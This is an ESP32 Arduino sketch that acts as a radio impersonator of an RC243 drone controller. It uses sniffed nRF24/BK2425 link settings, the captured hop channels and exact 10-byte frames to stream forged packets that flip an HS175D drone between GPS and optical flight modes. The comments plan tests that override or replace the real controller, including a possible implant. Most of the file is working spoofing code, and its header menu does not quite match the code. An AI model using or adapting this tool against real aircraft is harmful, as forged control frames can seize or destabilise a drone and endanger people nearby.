/*
  esp32_nrf24_optical_tx  —  RC243 link impersonator (GPS <-> OPTICAL mode switch)
  ================================================================================
  Sends the exact air-frame the RC243 controller transmits to flip the HS175D
  flight mode, using the BK2425 link parameters captured off the MM32<->BK2425
  SPI bus on 2026-07-01 (see dumps/rc_boot_config_2026-07-01.txt).

  Hardware: ESP32 (NodeMCU-32S) + nRF24L01+  (SAME wiring as the sniffer)
            CE = GPIO4, CSN = GPIO5, SPI = VSPI (SCK18/MISO19/MOSI23), 3V3 + cap.

  Captured link key (do NOT change unless a re-capture says so):
     TX_ADDR  = AB AC AD AE AF   (5-byte, written LSB-first: AB is byte0)
     AddrWidth= 5                 (SETUP_AW=0x03)
     DataRate = 1 Mbps            (RF_SETUP=0x04)
     CRC      = 16-bit / 2-byte   (CONFIG=0x4E -> EN_CRC=1, CRCO=1)
     AutoAck  = OFF               (EN_AA=0x00)
     Retries  = 0                 (SETUP_RETR=0x00)
     Hop set  = ch 25/41/57/73    (0x19/0x29/0x39/0x49); boot ch 9 (0x09)
     Payload  = 10 bytes

  Air payloads (10 bytes, exactly as seen after A0=W_TX_PAYLOAD):
     GPS/idle : 7E 00 00 00 00 20 00 00 00 B3
     OPTICAL  : 7E 00 00 00 00 20 40 00 00 73   (byte6=0x40 = optical flag)
  The mode bit is MOMENTARY on the real RC (~17 frames at the toggle edge), so we
  send a short burst across every hop channel rather than holding it forever.

  Serial (115200):
     o = burst OPTICAL frame  (GPS -> optical)
     g = burst GPS frame      (optical -> GPS)
     h = toggle continuous HOLD of the current frame (for experimentation)
     n = neutral/idle = same as g
     ? = print radio details

  CAVEATS (read dumps/rc_boot_config_2026-07-01.txt):
   - TX_ADDR was a single clean free-run read; re-confirm before trusting an implant.
   - Arm authority is still RC-only. Best first bench test = RC ON + armed, then press
     'o' and watch the drone flip (co-transmit). Then try RC OFF.
   - If nothing happens, the likeliest single wrong bit is address byte-order — flip
     REVERSE_ADDR to 1 and re-try.
*/

#include <SPI.h>
#include "RF24.h"
#include "printf.h"

// ---- radio object: match the sniffer (CE=4, CSN=5) ----
#if defined(__AVR_ATmega2560__)
  RF24 radio(49, 53);
#elif defined(__AVR_ATmega328P__)
  RF24 radio(9, 10);
#else                       // ESP32 (NodeMCU-32S) + everything else
  RF24 radio(4, 5);         // CE = GPIO4, CSN = GPIO5
#endif

// ---- captured link parameters ----
#define REVERSE_ADDR 0      // set 1 if no response — flips address byte order
static const uint8_t TX_ADDR_LSBFIRST[5] = { 0xAB, 0xAC, 0xAD, 0xAE, 0xAF };

// Hop pattern EXACTLY as captured (gps_base.sr): fixed rotation 19->29->39->49,
// 2 packets per channel, ~4.4 ms packet period (~227 pkt/s). We emulate the RC's
// rhythm rather than spraying blind, so our packets land in the drone's RX window.
static const uint8_t HOP[] = { 25, 41, 57, 73 };   // 0x19,0x29,0x39,0x49 (ascending)
static const uint8_t N_HOP = sizeof(HOP) / sizeof(HOP[0]);
static const uint8_t  PKTS_PER_CH   = 2;           // captured: 2 packets, then hop
static const uint16_t PKT_PERIOD_US = 4400;        // captured: ~4.4 ms between packets

// exact 10-byte air payloads
static const uint8_t FRAME_GPS[10]     = { 0x7E,0x00,0x00,0x00,0x00,0x20,0x00,0x00,0x00,0xB3 };
static const uint8_t FRAME_OPTICAL[10] = { 0x7E,0x00,0x00,0x00,0x00,0x20,0x40,0x00,0x00,0x73 };

// live frame streamed continuously (we ARE the RC); flip with o/g at runtime
const uint8_t* liveFrame = FRAME_GPS;
bool streaming = true;                              // stream on boot

void applyAddr() {
  uint8_t a[5];
  for (int i = 0; i < 5; i++)
    a[i] = REVERSE_ADDR ? TX_ADDR_LSBFIRST[4 - i] : TX_ADDR_LSBFIRST[i];
  radio.openWritingPipe(a);
}

void configureRadio() {
  radio.setAddressWidth(5);
  radio.setDataRate(RF24_1MBPS);
  radio.setCRCLength(RF24_CRC_16);     // 2-byte CRC (CONFIG CRCO=1)
  radio.setAutoAck(false);             // EN_AA = 0
  radio.setRetries(0, 0);              // SETUP_RETR = 0
  radio.setPayloadSize(10);            // static 10-byte payload
  radio.setPALevel(RF24_PA_HIGH);      // RF_SETUP power ~ mid/high
  radio.disableDynamicPayloads();
  applyAddr();
  radio.stopListening();               // TX mode
}

// Emulate ONE full RC hop cycle: each channel in order, PKTS_PER_CH packets,
// paced at the captured packet period. Reads liveFrame each packet so an o/g
// press flips GPS<->optical mid-stream exactly like pressing the RC mode button.
void streamHopCycle() {
  for (uint8_t h = 0; h < N_HOP; h++) {
    radio.setChannel(HOP[h]);
    for (uint8_t p = 0; p < PKTS_PER_CH; p++) {
      radio.write(liveFrame, 10);      // autoAck off -> fire and forget
      delayMicroseconds(PKT_PERIOD_US);
    }
  }
}

void setup() {
  Serial.begin(115200);
  while (!Serial) {}
  printf_begin();

  if (!radio.begin()) {
    Serial.println("radio NOT responding - check 3.3V, cap, common GND, wiring");
    while (1) {}
  }
  configureRadio();
  radio.printDetails();
  Serial.println();
  Serial.println("RC243 emulator ready - streaming GPS frames at captured cadence.");
  Serial.println("  o = switch to OPTICAL   g/n = switch to GPS");
  Serial.println("  s = pause/resume stream   ? = details");
}

void loop() {
  // Continuously emulate the RC's hop cycle so the drone stays phase-tracked to US.
  if (streaming) streamHopCycle();

  if (Serial.available()) {
    char c = Serial.read();
    switch (c) {
      case 'o': liveFrame = FRAME_OPTICAL; Serial.println("-> OPTICAL"); break;
      case 'g':
      case 'n': liveFrame = FRAME_GPS;     Serial.println("-> GPS");     break;
      case 's':
        streaming = !streaming;
        Serial.print("stream "); Serial.println(streaming ? "ON" : "OFF");
        break;
      case '?': radio.printDetails(); break;
      default: break;
    }
  }
}
